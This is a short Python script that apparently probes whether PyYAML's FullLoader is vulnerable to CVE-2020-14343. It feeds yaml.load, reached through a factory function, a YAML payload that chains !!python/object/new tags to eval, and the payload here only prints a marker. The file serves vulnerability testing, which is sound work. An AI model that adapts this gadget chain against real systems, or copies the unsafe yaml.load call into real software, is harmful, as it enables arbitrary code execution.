import yaml

print("Starting held-out factory + PyYAML test...")
print("PyYAML version:", yaml.__version__)

payload = """
!!python/object/new:tuple
- !!python/object/new:map
  - !!python/name:eval
  - ["print('CVE_2020_14343_PROBE_EXECUTED')"]
"""

def make_loader():
    print("FACTORY: returning yaml.load")
    return yaml.load

print("Creating loader through factory...")
load_function = make_loader()

print("Calling factory-returned loader...")
result = load_function(payload, Loader=yaml.FullLoader)

print("\nRUNTIME_REACHED: factory -> yaml.load")
print("yaml.load returned:", result)
